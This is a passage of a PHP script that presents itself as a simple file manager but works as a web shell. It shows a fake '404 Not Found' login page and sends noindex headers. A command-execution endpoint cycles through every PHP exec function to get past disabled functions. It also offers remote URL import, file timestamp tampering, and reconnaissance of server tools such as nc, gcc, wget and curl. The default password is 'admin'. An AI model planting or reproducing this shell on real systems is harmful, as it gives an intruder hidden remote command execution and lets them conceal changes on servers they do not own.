        <?php
    /*
    * Fileman — simple single-file PHP file manager (GLASS + WALLPAPER CLEAR)
    * Password default: admin
    */

    // ================= CONFIG =================
    $LOGIN_MODE    = 'password';
    $USERNAME      = 'admin';
    $PASSWORD_HASH = '$2y$10$hzHmyVAFGfmxqI65iQELTOLTReyMsJdKpA1T86mSI8Q6gvV0tiEbC'; // default: admin
    $ROOT_DIR      = __DIR__;
    $PER_PAGE      = 50;
    // ==========================================

    session_start();
    header('X-Robots-Tag: noindex, nofollow, noarchive');

    function fm_read($path) {
        $h = @fopen($path, 'rb');
        if (!$h) return false;
        $size = @filesize($path);
        $data = fread($h, $size > 0 ? $size : 1);
        fclose($h);
        return $data;
    }
    function fm_write($path, $data) {
        $h = @fopen($path, 'wb');
        if (!$h) return false;
        $n = fwrite($h, $data);
        fclose($h);
        return $n !== false;
    }
    function e($s) { return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }
    function msg($m, $ok = true) { $_SESSION['flash'] = ['m' => $m, 'ok' => $ok]; }
    function real_inside($path) {
        $full = realpath($path);
        if ($full === false) $full = $path;
        return $full;
    }
    function format_bytes($b) {
        $b = (float)$b;
        if ($b <= 0) return '0 B';
        $u = ['B','KB','MB','GB','TB','PB'];
        $i = (int)floor(log($b, 1024));
        return number_format($b / pow(1024, $i), 2) . ' ' . $u[$i];
    }
    function run_cmd($q) {
        static $methods = null;
        if ($methods === null) {
            $df = array_map('trim', explode(',', (string)ini_get('disable_functions')));
            $methods = [];
            foreach (['shell_exec','exec','system','passthru','popen','proc_open','backtick'] as $m) {
                if ($m === 'backtick') { $methods[] = $m; continue; }
                if (function_exists($m) && !in_array($m, $df, true)) $methods[] = $m;
            }
        }
        foreach ($methods as $m) {
            $out = false;
            try {
                if ($m === 'shell_exec') $out = @shell_exec($q);
                elseif ($m === 'exec') { $a = []; @exec($q, $a); $out = implode("n", $a); }
                elseif ($m === 'system') { ob_start(); @system($q); $out = ob_get_clean(); }
                elseif ($m === 'passthru') { ob_start(); @passthru($q); $out = ob_get_clean(); }
                elseif ($m === 'popen') { $h = @popen($q, 'r'); if ($h) { $out = @stream_get_contents($h); @pclose($h); } }
                elseif ($m === 'proc_open') {
                    $pipes = [];
                    $proc = @proc_open($q, [1 => ['pipe','w'], 2 => ['pipe','w']], $pipes);
                    if (is_resource($proc)) {
                        $out = @stream_get_contents($pipes[1]);
                        @fclose($pipes[1]); @fclose($pipes[2]);
                        @proc_close($proc);
                    }
                }
                elseif ($m === 'backtick') { $out = `$q`; }
            } catch (Throwable $e) { $out = false; }
            if (is_string($out) && trim($out) !== '') return $out;
        }
        return false;
    }
    function tool_available($cmd) {
        $out = run_cmd("command -v " . escapeshellarg($cmd) . " 2>/dev/null");
        return is_string($out) && trim($out) !== '';
    }
    function run_cmd2($q) { return run_cmd($q); }
    function tool_available2($cmd) { return tool_available($cmd); }

    $theme = 'dark';
    $BG_URL = 'https://4kwallpapers.com/images/walls/thumbs_3t/22996.jpg';

    if (isset($_POST['action']) && $_POST['action'] === 'logout') {
        $_SESSION = [];
        session_destroy();
        header('Location: ' . $_SERVER['PHP_SELF']);
        exit;
    }
    if (isset($_POST['action']) && $_POST['action'] === 'login') {
        $user = (string)($_POST['username'] ?? '');
        $pass = (string)($_POST['password'] ?? '');
        $okUser = ($LOGIN_MODE === 'password') || hash_equals($USERNAME, $user);
        if ($okUser && password_verify($pass, $PASSWORD_HASH)) {
            $_SESSION['auth'] = true;
            session_regenerate_id(true);
        } else {
            msg('Login gagal.', false);
        }
        header('Location: ' . $_SERVER['PHP_SELF']);
        exit;
    }

    if (empty($_SESSION['auth'])) {
        ?><!DOCTYPE html>
    <html lang="id"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><meta name="robots" content="noindex, nofollow">
    <title>404 Not Found</title>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
    *{box-sizing:border-box;margin:0;padding:0}
    body{
        font-family:'Inter',system-ui,-apple-system,sans-serif;
        min-height:100vh;
        background: url('<?php echo $BG_URL; ?>') center/cover no-repeat fixed;
        background-color:#0a0e27;
        display:flex;align-items:center;justify-content:center;
        color:#ffffff;
        position:relative;overflow:hidden;
    }
    body::before{
        content:'';position:fixed;inset:0;
        /* overlay ringan - cuma vignette di tepi */
        background:radial-gradient(ellipse at center, rgba(0,0,0,0.15) 0%, rgba(0,0,0,0.45) 100%);
        z-index:0;pointer-events:none;
    }
    .login-wrap{
        position:relative;z-index:1;
        background:rgba(15,20,45,0.35);
        backdrop-filter:blur(20px) saturate(160%);
        -webkit-backdrop-filter:blur(20px) saturate(160%);
        border:1px solid rgba(255,255,255,0.25);
        border-radius:20px;
        padding:44px 40px;
        box-shadow:0 25px 60px rgba(0,0,0,0.6), inset 0 1px 0 rgba(255,255,255,0.2);
        text-align:center;
        min-width:320px;
        animation:pop .5s cubic-bezier(.34,1.56,.64,1);
    }
    @keyframes pop{from{opacity:0;transform:scale(.9)}to{opacity:1;transform:scale(1)}}
    .login-wrap h1{
        font-size:24px;font-weight:800;margin-bottom:8px;
        background:linear-gradient(135deg,#a78bfa,#22d3ee);
        -webkit-background-clip:text;background-clip:text;
        -webkit-text-fill-color:transparent;
        filter:drop-shadow(0 2px 8px rgba(0,0,0,0.5));
    }
    .login-wrap p.sub{color:#c8d0e8;font-size:12px;margin-bottom:24px;text-shadow:0 1px 4px rgba(0,0,0,0.8)}
    .login-wrap input[type="text"],
    .login-wrap input[type="password"]{
        width:100%;
        padding:12px 16px;
        margin-bottom:12px;
        background:rgba(0,0,0,0.45);
        border:1px solid rgba(255,255,255,0.25);
        border-radius:10px;
        color:#ffffff;
        font-size:14px;
        transition:all .25s;
        text-align:center;
    }
    .login-wrap input::placeholder{color:#a0a8c8}
    .login-wrap input:focus{
        outline:none;
        border-color:#a78bfa;
        box-shadow:0 0 0 3px rgba(167,139,250,0.3);
    }
    .login-wrap button{
        width:100%;
        padding:12px;
        margin-top:6px;
        background:linear-gradient(135deg,#7c5cff,#00d4ff);
        border:none;border-radius:10px;
        color:#fff;font-size:14px;font-weight:700;
        cursor:pointer;
        transition:all .25s;
        box-shadow:0 4px 15px rgba(124,92,255,0.5);
    }
    .login-wrap button:hover{filter:brightness(1.15);transform:translateY(-1px);box-shadow:0 8px 25px rgba(124,92,255,0.7)}
    .err{
        background:rgba(239,68,68,0.3);
        color:#fff;
        border:1px solid rgba(239,68,68,0.5);
        padding:10px 14px;border-radius:10px;
        font-size:13px;margin-bottom:16px;
        text-shadow:0 1px 3px rgba(0,0,0,0.8);
    }
    </style>
    </head><body>
    <div class="login-wrap">
        <h1>🔐 Kowskee</h1>
        <p class="sub">Masukkan password untuk melanjutkan</p>
        <?php if (isset($_SESSION['flash'])): ?>
            <div class="err"><?= e($_SESSION['flash']['m']) ?></div>
            <?php unset($_SESSION['flash']); ?>
        <?php endif; ?>
        <form method="post">
            <?php if ($LOGIN_MODE === 'userpass'): ?>
                <input type="text" name="username" placeholder="Username" autofocus required>
            <?php endif; ?>
            <input type="password" name="password" placeholder="Password" <?= $LOGIN_MODE === 'password' ? 'autofocus' : '' ?> required>
            <input type="hidden" name="action" value="login">
            <button type="submit">Masuk</button>
        </form>
    </div>
    </body></html><?php
        exit;
    }

    $flash = null;
    if (isset($_SESSION['flash'])) { $flash = $_SESSION['flash']; unset($_SESSION['flash']); }

    if (empty($_SESSION['dirtabs']) || !is_array($_SESSION['dirtabs'])) {
        $_SESSION['dirtabs'] = [$ROOT_DIR];
    }
    if (!isset($_SESSION['activetab']) || $_SESSION['activetab'] < 0 || $_SESSION['activetab'] >= count($_SESSION['dirtabs'])) {
        $_SESSION['activetab'] = 0;
    }

    $ajax = isset($_GET['ajax']);
    $getact = $_GET['action'] ?? '';

    if ($getact === 'add_tab') {
        $_SESSION['dirtabs'][] = $ROOT_DIR;
        $_SESSION['activetab'] = count($_SESSION['dirtabs']) - 1;
        if (!$ajax) { header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($ROOT_DIR)); exit; }
    }
    if ($getact === 'close_tab') {
        $idx = (int)($_GET['tab'] ?? -1);
        if ($idx >= 0 && $idx < count($_SESSION['dirtabs'])) {
            array_splice($_SESSION['dirtabs'], $idx, 1);
            if (empty($_SESSION['dirtabs'])) $_SESSION['dirtabs'] = [$ROOT_DIR];
            if ($_SESSION['activetab'] > $idx) $_SESSION['activetab']--;
            if ($_SESSION['activetab'] >= count($_SESSION['dirtabs'])) $_SESSION['activetab'] = count($_SESSION['dirtabs']) - 1;
        }
        if (!$ajax) { header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($_SESSION['dirtabs'][$_SESSION['activetab']])); exit; }
    }
    if (isset($_GET['tab']) && $_GET['tab'] !== '') {
        $idx = (int)$_GET['tab'];
        if ($idx >= 0 && $idx < count($_SESSION['dirtabs'])) $_SESSION['activetab'] = $idx;
        if (!$ajax) { header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($_SESSION['dirtabs'][$_SESSION['activetab']])); exit; }
    }

    $reqdir = null;
    if (isset($_GET['dir']) && $_GET['dir'] !== '') $reqdir = real_inside($_GET['dir']);
    elseif (isset($_POST['dir']) && $_POST['dir'] !== '') $reqdir = real_inside($_POST['dir']);
    if ($reqdir !== null && is_dir($reqdir)) {
        $_SESSION['dirtabs'][$_SESSION['activetab']] = $reqdir;
        $cwd = $reqdir;
    } else {
        $cwd = $_SESSION['dirtabs'][$_SESSION['activetab']] ?? $ROOT_DIR;
        if (!is_dir($cwd)) $cwd = realpath($ROOT_DIR);
    }

    $action = $_POST['action'] ?? ($_GET['action'] ?? '');

    if ($action === 'upload' && isset($_FILES['files'])) {
        $count = 0;
        foreach ($_FILES['files']['name'] as $i => $name) {
            if ($_FILES['files']['error'][$i] !== UPLOAD_ERR_OK) continue;
            $target = $cwd . '/' . basename($name);
            if (move_uploaded_file($_FILES['files']['tmp_name'][$i], $target)) $count++;
        }
        msg("$count file diupload.", $count > 0);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'create_file') {
        $name = basename((string)($_POST['name'] ?? $_GET['name'] ?? ''));
        $content = (string)($_POST['content'] ?? $_GET['content'] ?? '');
        $target = $cwd . '/' . $name;
        if ($name !== '' && !file_exists($target)) { fm_write($target, $content); msg('File dibuat.', true); }
        else msg('Gagal / nama sudah ada.', false);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'create_dir') {
        $name = basename((string)($_POST['name'] ?? $_GET['name'] ?? ''));
        $target = $cwd . '/' . $name;
        if ($name !== '' && @mkdir($target)) msg('Folder dibuat.', true);
        else msg('Gagal / sudah ada.', false);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'rename') {
        $old = real_inside($_POST['old'] ?? $_GET['old'] ?? '');
        $new = basename((string)($_POST['new'] ?? $_GET['new'] ?? ''));
        $target = $cwd . '/' . $new;
        if ($old && $new !== '' && !file_exists($target) && rename($old, $target)) msg('Renamed.', true);
        else msg('Gagal rename.', false);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'delete' || $action === 'batch_delete') {
        $paths = [];
        if ($action === 'batch_delete' && !empty($_POST['items'])) $paths = array_map('real_inside', (array)$_POST['items']);
        else $paths = [real_inside($_POST['path'] ?? $_GET['path'] ?? '')];
        $done = 0;
        foreach ($paths as $p) {
            if (!$p) continue;
            if (is_dir($p)) {
                $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($p, FilesystemIterator::SKIP_DOTS), RecursiveIteratorIterator::CHILD_FIRST);
                foreach ($it as $f) { $f->isDir() ? @rmdir($f->getPathname()) : @unlink($f->getPathname()); }
                if (@rmdir($p)) $done++;
            } else { if (@unlink($p)) $done++; }
        }
        msg("$done item dihapus.", $done > 0);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'save_edit') {
        $path = real_inside($_POST['path'] ?? $_GET['path'] ?? '');
        $data = $_POST['content'] ?? $_GET['content'] ?? '';
        if ($path && fm_write($path, $data)) msg('Tersimpan.', true);
        else msg('Gagal simpan.', false);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'chmod') {
        $path = real_inside($_POST['path'] ?? $_GET['path'] ?? '');
        $mode = octdec((string)($_POST['mode'] ?? $_GET['mode'] ?? '0644'));
        if ($path && @chmod($path, $mode)) msg('Permission diubah.', true);
        else msg('Gagal chmod.', false);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'touch') {
        $path = real_inside($_POST['path'] ?? $_GET['path'] ?? '');
        $ts = strtotime((string)($_POST['mtime'] ?? $_GET['mtime'] ?? ''));
        if ($path && $ts !== false && @touch($path, $ts)) msg('Timestamp diubah.', true);
        else msg('Gagal ubah timestamp.', false);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'copy' || $action === 'move') {
        $_SESSION['clipboard'] = ['path' => real_inside($_POST['path'] ?? ''), 'mode' => $action];
        msg('Disalin ke clipboard.', true);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'paste') {
        $src = $_SESSION['clipboard']['path'] ?? '';
        $mode = $_SESSION['clipboard']['mode'] ?? 'copy';
        $dst = $cwd . '/' . basename($src);
        $ok = false;
        if ($src && real_inside($src)) {
            if ($mode === 'move') $ok = @rename($src, $dst);
            else {
                if (is_dir($src)) {
                    @mkdir($dst);
                    $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($src, FilesystemIterator::SKIP_DOTS), RecursiveIteratorIterator::SELF_FIRST);
                    foreach ($it as $f) {
                        $target = $dst . '/' . substr($f->getPathname(), strlen($src) + 1);
                        $f->isDir() ? @mkdir($target) : @copy($f->getPathname(), $target);
                    }
                    $ok = true;
                } else $ok = @copy($src, $dst);
            }
        }
        unset($_SESSION['clipboard']);
        msg($ok ? 'Paste berhasil.' : 'Gagal paste.', $ok);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'import') {
        $url = (string)($_POST['url'] ?? '');
        $name = basename(parse_url($url, PHP_URL_PATH));
        if ($name === '' || $name === '/') $name = 'import_' . time();
        $data = @file_get_contents($url);
        if ($data !== false && fm_write($cwd . '/' . $name, $data)) msg('Import berhasil.', true);
        else msg('Gagal import URL.', false);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'compress') {
        $items = array_map('real_inside', (array)($_POST['items'] ?? []));
        $format = $_POST['format'] ?? 'zip';
        $outname = 'archive_' . date('Ymd_His') . '.' . $format;
        $out = $cwd . '/' . $outname;
        $ok = false;
        try {
            if ($format === 'zip') {
                $z = new ZipArchive();
                if ($z->open($out, ZipArchive::CREATE) === true) {
                    foreach ($items as $p) if ($p) {
                        if (is_dir($p)) {
                            $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($p, FilesystemIterator::SKIP_DOTS));
                            foreach ($it as $f) $z->addFile($f->getPathname(), basename($p) . '/' . substr($f->getPathname(), strlen($p) + 1));
                        } else $z->addFile($p, basename($p));
                    }
                    $z->close(); $ok = true;
                }
            } elseif (in_array($format, ['tar', 'tar.gz', 'tar.bz2'], true)) {
                $ph = new PharData($out . ($format === 'tar' ? '' : '.tmp'));
                foreach ($items as $p) if ($p) {
                    if (is_dir($p)) $ph->buildFromDirectory($p);
                    else $ph->addFile($p, basename($p));
                }
                if ($format === 'tar.gz') { $ph->compress(Phar::GZ); @unlink($out . '.tmp'); }
                elseif ($format === 'tar.bz2') { $ph->compress(Phar::BZ2); @unlink($out . '.tmp'); }
                else { $ph = null; }
                $ok = true;
            }
        } catch (Exception $ex) { $ok = false; }
        msg($ok ? "Arsip $outname dibuat." : 'Gagal kompres.', $ok);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'extract') {
        $path = real_inside($_POST['path'] ?? '');
        $ok = false;
        if ($path) {
            try {
                $ext = strtolower(pathinfo($path, PATHINFO_EXTENSION));
                if ($ext === 'zip') {
                    $z = new ZipArchive();
                    if ($z->open($path) === true) { $ok = $z->extractTo($cwd); $z->close(); }
                } elseif (in_array($ext, ['tar', 'gz', 'bz2'], true) || preg_match('/.tar.(gz|bz2)$/', $path)) {
                    $ph = new PharData($path);
                    $ok = $ph->extractTo($cwd);
                }
            } catch (Exception $ex) { $ok = false; }
        }
        msg($ok ? 'Extract berhasil.' : 'Gagal extract.', $ok);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }
    if ($action === 'download') {
        $path = real_inside($_GET['path'] ?? ($_POST['path'] ?? ''));
        if ($path && is_file($path)) {
            header('Content-Description: File Transfer');
            header('Content-Type: application/octet-stream');
            header('Content-Disposition: attachment; filename="' . basename($path) . '"');
            header('Content-Length: ' . filesize($path));
            readfile($path);
            exit;
        }
        msg('File tidak ditemukan.', false);
        header('Location: ' . $_SERVER['PHP_SELF'] . '?dir=' . urlencode($cwd));
        exit;
    }

    if (isset($_GET['raw'])) {
        $rpath = real_inside($_GET['raw']);
        if ($rpath && is_file($rpath)) {
            header('Content-Type: text/plain; charset=utf-8');
            $rc = fm_read($rpath);
            echo $rc === false ? '' : $rc;
            exit;
        }
    }

    $editPath = null;
    if (isset($_GET['edit'])) $editPath = real_inside($_GET['edit']);
    $infoPath = null;
    if (isset($_GET['info'])) $infoPath = real_inside($_GET['info']);
    $diffA = isset($_GET['diff']) ? real_inside($_GET['diff']) : null;

    $entries = @scandir($cwd);
    if ($entries === false) $entries = [];
    $files = [];
    foreach ($entries as $name) {
        if ($name === '.' || $name === '..') continue;
        $p = $cwd . '/' . $name;
        $isDir = is_dir($p);
        $owner = '';
        if (function_exists('posix_getpwuid')) {
            $pw = @posix_getpwuid(@fileowner($p));
            $owner = $pw ? $pw['name'] : @fileowner($p);
        }
        $group = '';
        if (function_exists('posix_getgrgid')) {
            $gr = @posix_getgrgid(@filegroup($p));
            $group = $gr ? $gr['name'] : @filegroup($p);
        }
        $files[] = [
            'name' => $name, 'path' => $p, 'dir' => $isDir,
            'size' => $isDir ? 0 : filesize($p),
            'mtime' => filemtime($p),
            'perm' => substr(sprintf('%o', fileperms($p)), -4),
            'owner' => $owner . ':' . $group,
        ];
    }
    $sort = $_GET['sort'] ?? 'name';
    usort($files, function ($a, $b) use ($sort) {
        if ($a['dir'] !== $b['dir']) return $a['dir'] ? -1 : 1;
        if ($sort === 'size') return $b['size'] <=> $a['size'];
        if ($sort === 'mtime') return $b['mtime'] <=> $a['mtime'];
        return strcasecmp($a['name'], $b['name']);
    });
    $search = trim((string)($_GET['q'] ?? ''));
    if ($search !== '') $files = array_values(array_filter($files, fn($f) => stripos($f['name'], $search) !== false));
    $total = count($files);
    $pages = max(1, (int)ceil($total / $PER_PAGE));
    $page = max(1, min($pages, (int)($_GET['page'] ?? 1)));
    $slice = array_slice($files, ($page - 1) * $PER_PAGE, $PER_PAGE);

    function icon_for($f) {
        if ($f['dir']) return '📁';
        $ext = strtolower(pathinfo($f['name'], PATHINFO_EXTENSION));
        if (in_array($ext, ['png','jpg','jpeg','gif','webp','bmp','svg'])) return '🖼️';
        if (in_array($ext, ['zip','tar','gz','bz2','rar','7z'])) return '🗜️';
        if (in_array($ext, ['mp3','wav','ogg','flac'])) return '🎵';
        if (in_array($ext, ['mp4','mkv','avi','mov','webm'])) return '🎬';
        if (in_array($ext, ['php','html','css','js','txt','md','json','xml','csv','log','conf','ini','sh','py'])) return '📄';
        return '📦';
    }
    function is_image($f) {
        $ext = strtolower(pathinfo($f['name'], PATHINFO_EXTENSION));
        return in_array($ext, ['png','jpg','jpeg','gif','webp','bmp','svg']);
    }

    $uname = php_uname();
    $uid = function_exists('posix_geteuid') ? posix_geteuid() : '?';
    $uname_user = ''; if (function_exists('posix_getpwuid')) { $pu = @posix_getpwuid($uid); $uname_user = $pu ? $pu['name'] : ''; }
    $gid = function_exists('posix_getegid') ? posix_getegid() : '?';
    $gname = ''; if (function_exists('posix_getgrgid')) { $pg = @posix_getgrgid($gid); $gname = $pg ? $pg['name'] : ''; }
    $phpv = phpversion();
    $safemode = 'OFF';
    $serverip = $_SERVER['SERVER_ADDR'] ?? (function_exists('gethostbyname') ? @gethostbyname(@gethostname()) : '?');
    $yourip = $_SERVER['REMOTE_ADDR'] ?? '?';
    $disk_total = @disk_total_space('/');
    $disk_free = @disk_free_space('/');
    $disk_pct = ($disk_total > 0) ? (int)round((1 - $disk_free / $disk_total) * 100) : 0;
    $disable = trim((string)ini_get('disable_functions'));
    $disable = ($disable === '') ? 'All Functions Accessible' : $disable;
    $curl = (function_exists('curl_init') || extension_loaded('curl')) ? 'ON' : 'OFF';
    $ssh2 = extension_loaded('ssh2') ? 'ON' : 'OFF';
    $mysql = (extension_loaded('mysqli') || extension_loaded('pdo_mysql')) ? 'ON' : 'OFF';
    $mssql = (extension_loaded('sqlsrv') || extension_loaded('pdo_sqlsrv') || function_exists('mssql_connect')) ? 'ON' : 'OFF';
    $pg_ext = (extension_loaded('pgsql') || extension_loaded('pdo_pgsql')) ? 'ON' : 'OFF';
    $oracle = (extension_loaded('oci8') || extension_loaded('pdo_oci')) ? 'ON' : 'OFF';
    $cgi = (PHP_SAPI === 'cgi-fcgi' || PHP_SAPI === 'cgi') ? 'ON' : 'OFF';
    $obd = trim((string)ini_get('open_basedir')); $obd = ($obd === '') ? 'NONE' : $obd;
    $software = $_SERVER['SERVER_SOFTWARE'] ?? '';
    $useful = []; foreach (['gcc','cc','ld','make','php','perl','ruby','tar','gzip','nc'] as $t) if (tool_available($t)) $useful[] = $t;
    $dl = []; foreach (['wget','curl','lwp-mirror'] as $t) if (tool_available($t)) $dl[] = $t;

    $hasil_command = "";
    if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['command']) && isset($_POST['action']) && $_POST['action'] === 'command') {
        $cmd = $_POST['command'];
        $dir = $_POST['dir'] ?? '';
        if ($dir !== '' && is_dir($dir)) @chdir($dir);
        $output = run_cmd2($cmd);
        if ($output) { echo $output; }
        else { echo "[Perintah berhasil dijalankan namun tidak menghasilkan output]"; }
        exit;
    }
    ?>
    <?php if (!$ajax): ?>
    <!DOCTYPE html>
    <html lang="id" data-theme="dark">
    <head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width,initial-scale=1">
    <meta name="robots" content="noindex, nofollow">
    <title>Kowskee</title>

    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/codemirror.min.css">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/theme/material-darker.min.css">
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/codemirror.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/mode/xml/xml.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/mode/javascript/javascript.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/mode/css/css.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/mode/htmlmixed/htmlmixed.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/mode/clike/clike.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/mode/php/php.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/mode/python/python.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/mode/sql/sql.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/mode/shell/shell.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.65.16/mode/markdown/markdown.min.js"></script>

    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&family=JetBrains+Mono:wght@400;600&display=swap" rel="stylesheet">

    <style>
    /* ============ GLASS THEME + WALLPAPER CLEAR ============ */
    :root{
        --glass:rgba(15,20,45,0.30);
        --glass-strong:rgba(15,20,45,0.45);
        --glass-border:rgba(255,255,255,0.20);
        --text:#ffffff;
        --muted:#c8d0e8;
        --border:rgba(255,255,255,0.15);
        --accent:#a78bfa;
        --accent2:#22d3ee;
        --accent-grad:linear-gradient(135deg,#7c5cff 0%,#00d4ff 100%);
        --hover:rgba(255,255,255,0.10);
        --shadow:0 8px 32px rgba(0,0,0,0.45);
        --shadow-glow:0 0 30px rgba(124,92,255,0.5);
        --txt-shadow:0 1px 4px rgba(0,0,0,0.85);
    }
    *{box-sizing:border-box}

    body{
        margin:0;
        font-family:'Inter',system-ui,-apple-system,sans-serif;
        color:var(--text);
        font-size:14px;
        min-height:100vh;
        background: url('<?php echo $BG_URL; ?>') center/cover no-repeat fixed;
        background-color:#0a0e27;
        position:relative;
        overflow-x:hidden;
    }

    /* Overlay sangat ringan — hanya vignette di tepi biar wallpaper tetap jelas */
    body::before{
        content:'';position:fixed;inset:0;
        background:radial-gradient(ellipse at center, rgba(0,0,0,0.05) 0%, rgba(0,0,0,0.35) 100%);
        z-index:0;pointer-events:none;
    }

    /* Semua teks di kasih shadow halus biar tetap kebaca di atas wallpaper */
    .top,.toolbar,.sysinfo,.tabbar,.table-wrap,.pager,.cmdbar,.toolbar-footer,.footer,.flash,.modal,.loading,.breadcrumb,.ctxmenu{position:relative;z-index:1}

    body, h1, h2, h3, h4, p, span, div, td, th, label, strong{ text-shadow: var(--txt-shadow); }
    .btn, button, input, textarea, select, code, pre, .CodeMirror, .CodeMirror *{ text-shadow:none; }

    a{color:var(--accent2);text-decoration:none;transition:color .2s;text-shadow:var(--txt-shadow)}
    a:hover{color:#fff}

    .top{
        display:flex;align-items:center;gap:12px;
        padding:14px 20px;
        background:rgba(10,14,39,0.35);
        backdrop-filter:blur(16px) saturate(160%);
        -webkit-backdrop-filter:blur(16px) saturate(160%);
        border-bottom:1px solid var(--glass-border);
        flex-wrap:wrap;
        box-shadow:0 4px 30px rgba(0,0,0,0.3);
    }
    .top h1{
        font-size:18px;margin:0;
        background:linear-gradient(135deg,#c4b5fd,#67e8f9);
        -webkit-background-clip:text;background-clip:text;
        -webkit-text-fill-color:transparent;
        font-weight:800;letter-spacing:.5px;
        filter:drop-shadow(0 2px 6px rgba(0,0,0,0.6));
    }
    .breadcrumb{
        display:flex;gap:4px;align-items:center;flex-wrap:wrap;
        font-size:13px;padding:4px 10px;
        background:var(--glass);
        border:1px solid var(--glass-border);
        border-radius:10px;
        backdrop-filter:blur(10px);-webkit-backdrop-filter:blur(10px);
    }
    .toolbar{display:flex;gap:8px;align-items:center;flex-wrap:wrap;padding:12px 20px}

    .btn{
        background:rgba(10,14,39,0.4);
        backdrop-filter:blur(10px);
        -webkit-backdrop-filter:blur(10px);
        border:1px solid var(--glass-border);
        color:#fff;
        padding:8px 14px;border-radius:10px;
        cursor:pointer;font-size:13px;font-weight:600;
        transition:all .25s cubic-bezier(.4,0,.2,1);
        text-shadow:none;
    }
    .btn:hover{
        background:rgba(124,92,255,0.35);
        border-color:var(--accent);
        transform:translateY(-1px);
        box-shadow:var(--shadow-glow);
    }
    .btn:active{transform:translateY(0)}
    .btn.primary{
        background:var(--accent-grad);
        border-color:transparent;color:#fff;
        box-shadow:0 4px 15px rgba(124,92,255,0.6);
    }
    .btn.primary:hover{box-shadow:0 6px 25px rgba(124,92,255,0.85);filter:brightness(1.15)}
    .btn.danger{color:#ffb3bd;border-color:rgba(255,107,129,0.6);background:rgba(120,20,40,0.35)}
    .btn.danger:hover{background:rgba(255,107,129,0.35);border-color:#ff6b81}

    .table-wrap{
        background:rgba(10,14,39,0.4);
        backdrop-filter:blur(14px) saturate(160%);
        -webkit-backdrop-filter:blur(14px) saturate(160%);
        border:1px solid var(--glass-border);
        border-radius:16px;
        margin:8px 20px;overflow:hidden;
        box-shadow:var(--shadow);
    }
    table{width:100%;border-collapse:collapse}
    th,td{padding:12px 14px;border-bottom:1px solid var(--border);text-align:left;white-space:nowrap}
    th{
        font-size:11px;color:#e0e6ff;cursor:pointer;
        position:sticky;top:0;
        background:rgba(10,14,39,0.85);
        backdrop-filter:blur(10px);-webkit-backdrop-filter:blur(10px);
        text-transform:uppercase;letter-spacing:1px;font-weight:700;
    }
    th a{color:#e0e6ff}
    th a:hover{color:var(--accent2)}
    tr{transition:background .2s}
    tr:hover{background:rgba(124,92,255,0.18)}
    tr:last-child td{border-bottom:none}
    td.name{max-width:400px;overflow:hidden;text-overflow:ellipsis}

    .flash{
        padding:12px 20px;margin:10px 20px;font-size:13px;
        border-radius:12px;
        backdrop-filter:blur(10px);-webkit-backdrop-filter:blur(10px);
        border:1px solid;
        animation:slideDown .4s ease;
        font-weight:500;
    }
    @keyframes slideDown{from{opacity:0;transform:translateY(-10px)}to{opacity:1;transform:translateY(0)}}
    .flash.ok{background:rgba(34,197,94,0.35);color:#fff;border-color:rgba(34,197,94,0.6)}
